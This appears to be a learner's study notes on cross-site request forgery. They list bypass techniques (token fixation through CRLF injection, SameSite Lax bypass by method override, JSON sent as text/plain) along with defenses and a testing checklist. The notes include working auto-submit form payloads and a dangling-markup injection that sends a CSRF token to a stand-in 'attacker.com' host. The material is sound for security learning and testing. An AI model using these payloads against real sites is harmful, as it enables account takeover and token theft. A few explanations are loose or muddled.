# CSRF (Cross-Site Request Forgery)

Let attackers induce the user to do unwanted actions on a site where they're authenticated.

## Conditions (required for CSRF to be possible)

- A relevant action exists — something worth forging (change email/username, change password, transfer funds, etc.)
- Cookie-based session handling — so the browser sends the session automatically, no attacker-known token needed
- No unpredictable request parameter — no CSRF token, or the token is broken/skippable

## SameSite

Default browser defense mechanism for most modern sites. 3 values:

- **Strict**: Cookies are never sent in cross-site requests.
- **Lax** (Chrome's default): Cookies are only sent cross-site during top-level GET navigations (like clicking a link).
- **None**: Cookies are always sent cross-site, but must include the `Secure` attribute (HTTPS only).

---

## Old Bypasses

- Remove the token entirely
- Weak token — guessable / low entropy
- Reusable — can be used more than once, or for another user (not tied to session)
- Change request method (POST → GET)
- Check Content-Type — does the server actually enforce it, or just parse whatever body arrives
- Check Referrer header — is it validated, and how strictly (some only check the header _exists_, some check it starts with the right domain, which can be bypassed with `https://legit-site.com.attacker.com`)

```html
<!-- Examples -->
<img src="https://website.com/email/change?email=ahmed@.com" />
```

```html
<form action="https://website.com/email/change" method="POST">
	<input type="hidden" name="email" value="pwned@evil-user.net" />
</form>
<script> document.forms[0].submit(); </script>
```

---

## Interesting Bypasses

### CSRF token tied to a non-session value

Server verifies the token is _valid_, but not that it _belongs to the current user_. Test: grab your own valid token, try submitting it while authenticated as another user (or vice versa) — if accepted, it's not session-bound.

### CRLF injection to plant your own cookie (token fixation)

To make this work you need an input parameter reflected into a `Set-Cookie`-style response, or a cache/response header injection point — like `LastSearchTerm` used for caching the search.

```
Search for: test%0d%0aSet-Cookie:%20csrf=token%3b%20Path=/%3b%20SameSite=None
```

This injects a new `Set-Cookie` header.

**Attention:** with CRLF injection you must specify `Path=/` to make the cookie apply to all pages — otherwise the cookie only applies to the path of the response that set it. (Learned it the hard way.)

```html
<!-- Payload Example -->
<form action="https://0a780012036034ea81b20c4700fd0071.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="moaz22@gmail.com" />
      <input type="hidden" name="csrf" value="token" />
</form>
<img src="https://0a780012036034ea81b20c4700fd0071.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=token%3b%20Path=/%3b%20SameSite=None "
     onerror="document.forms[0].submit()" />
```

### Bypassing Lax to send POST

One condition of Lax is that it only allows GET. We can use backend method-override support to smuggle a POST through a GET-looking request. Some frameworks (e.g. Symfony) support parameter overriding via `_method=POST`.

```html
<!-- Server-side method override -->
<form action="https://bank.com/transfer-payment" method="GET">
  <input type="hidden" name="_method" value="POST">
  <input type="hidden" name="recipient" value="hacker">
  <input type="hidden" name="amount" value="1000000">
</form>
```

Other override params to try: `X-HTTP-Method-Override` header, `_method`, `method`, `X-HTTP-Method`.

### Strict bypass via GET redirect

Depends on site functionality that redirects (only works if the sensitive action itself accepts GET).

1. Find a redirect endpoint (open redirect or internal redirect)
2. Make it redirect to `/change-email`
3. Add the malicious parameters — if it works, it's exploitable CSRF

Why this works: Strict blocks cookies on cross-site _navigation_, but a top-level navigation that _lands_ on your site after a redirect chain can still count as same-site by the time the final request fires, depending on browser/redirect type.

### CSRF token generation weaknesses
idk why this bug exist , if there a lazy WAF validating the CSRF tokens there 

```http
POST /update_email HTTP/1.1
Host: bank.example.com
Cookie: session_id=victim_secret_session_xyz
Content-Type: application/x-www-form-urlencoded
Content-Length: 125

csrf_token=a1b2c3d4e5f67890&new_email=attacker@evil.com&confirm_email=attacker@evil.com
```

Put the CSRF token as the **first** field in the form (some legacy parsers/WAFs only inspect early parameters).

### CSRF Chained with XSS
Steal the CSRF token

```html
<!-- The site form -->
<form action="/update-email" method="POST">
   <input type="text" value="[user_data]"> <!--USername for example without Sanitization XSS-->
   <input type="hidden" name="csrf-token" value="SECRET_TOKEN_123">
   <input type="submit" value="Update">
</form>
```

Injecting `<img src='http://attacker.com/log?data=` (unterminated) into `user_data` — since the browser never finds the closing `'`, it swallows everything after it, including the hidden CSRF token field, and sends it all to the attacker's server:

```html
<input type="text" value="<img src='http://attacker.com/log?data=">
<input type="hidden" name="csrf-token" value="SECRET_TOKEN_123"> ...
```

### Delete the Referrer header

```html
<meta name="referrer" content="never">
```

Useful when the server's only CSRF defense is "reject if Referer is missing/wrong" — some implementations only reject if Referer is present and _wrong_, and silently allow if it's _absent_.

### CSRF + XSS

If you have XSS anywhere on the same origin, CSRF tokens are irrelevant — JS can read the token from the DOM/cookie and just send the authenticated request directly:

```js
fetch('/settings/update-email', {
  method: 'POST',
  body: 'new_email=hacker@evil.com',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
});
```

---

## JSON / CORS considerations (why some APIs resist CSRF "for free")

A plain HTML form can only send: `GET`/`POST`, with `Content-Type` of `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain` — and cannot set custom headers. So:

- If an endpoint **requires** `Content-Type: application/json`, a naive form-based CSRF PoC will fail, because forms can't produce that header without triggering a CORS preflight (which the server would then have to explicitly allow via CORS headers).
- **Bypass to watch for:** some backends parse the body as JSON regardless of declared Content-Type. In that case, send the JSON payload with `Content-Type: text/plain` (form-postable, no preflight) — if the server still parses it as JSON, CSRF works.

```html
<form action="https://site.com/api/update-email" method="POST" enctype="text/plain">
  <input name='{"email":"hacker@evil.com","x":"' value='"}' />
</form>
```

- If an endpoint requires a **custom header** (e.g. `X-Requested-With: XMLHttpRequest`), that's a real CSRF defense — forms/img/simple fetch can't set custom headers cross-origin without a CORS preflight the server must approve.

---

## Defenses (know these so you can test whether they're actually implemented correctly)

- **Synchronizer Token Pattern** — token generated server-side, tied to the user's session, validated on every state-changing request. The "correct" way. Test: is it actually tied to session, or just "any valid token accepted" (see Interesting Bypasses above)?
- **Double-submit cookie pattern** — token sent both as a cookie and as a request param, server checks they match. Weaker than synchronizer pattern because it doesn't require server-side state — but also weaker security-wise if an attacker can set cookies on the victim's browser (see CRLF/token-fixation bypass above — this is exactly why that attack works).
- **SameSite cookies** — Strict/Lax/None, see above. Good baseline defense but not sufficient alone (method override, GET-based state changes, subdomain issues, older browsers).
- **Origin / Referer validation** — checking `Origin` header (present on all modern cross-origin POSTs) is generally more reliable than `Referer` (easier to strip/spoof, privacy features may omit it). Test: is it checked at all? Checked strictly (exact match) or loosely (`.includes("site.com")` — bypassable with `evil-site.com.attacker.com` or `site.com.attacker.com`)?
- **Custom header requirement** — e.g. requiring `X-Requested-With`. Simple, effective against classic form-based CSRF since it can't be set without a preflight.
- **Re-authentication for sensitive actions** — password confirmation before email/password change, as defense-in-depth even if a CSRF bypass exists.

---

## Testing / triage checklist (run through this on every state-changing endpoint)

1. Does the request change state? (if it's just a GET that reads data, it's not CSRF — could still be worth noting for other issues)
2. Is there a CSRF token? If yes:
    - Remove it entirely — does the request still succeed?
    - Reuse a token from another session/user — does it work?
    - Reuse the _same_ token twice — is it single-use or not?
    - Swap GET/POST — does the token check get skipped on one method?
3. Check the cookie's `SameSite` attribute (DevTools → Application → Cookies). Strict / Lax / None / not set (defaults vary by browser)?
4. If Lax: can you get a GET-based version of the action to work? Try method override params (`_method`, `X-HTTP-Method-Override`).
5. If Strict: is there an open redirect or internal redirect that lands on the sensitive GET endpoint?
6. Check Origin/Referer validation — present? strict match or substring match? what happens if headers are stripped?
7. If Content-Type is restricted to JSON — try `text/plain` with a JSON-shaped body.
8. Build a PoC — Burp has a built-in "Generate CSRF PoC" (right-click request → Engagement tools), or hand-roll the auto-submit form/img.
9. **Chain to impact.** A CSRF that changes a display name is low severity; one that changes email/password (→ account takeover via password reset) is critical. Always state the real-world impact, not just "CSRF exists."

---

## Clickjacking (the CSRF sibling — worth distinguishing)

Both abuse the browser automatically trusting/authenticating the user, but clickjacking tricks the user into _clicking_ a hidden/disguised element (an iframe of the real site) rather than forging a request outright. Defense: `X-Frame-Options` / `Content-Security-Policy: frame-ancestors`. Worth checking alongside CSRF since reports/interviews often expect you to know the difference.

---

## References to fill in later

- Add 1–2 real bug bounty writeup links per bypass type above (SameSite bypass, token-fixation via CRLF, JSON/text-plain smuggling) for future reference.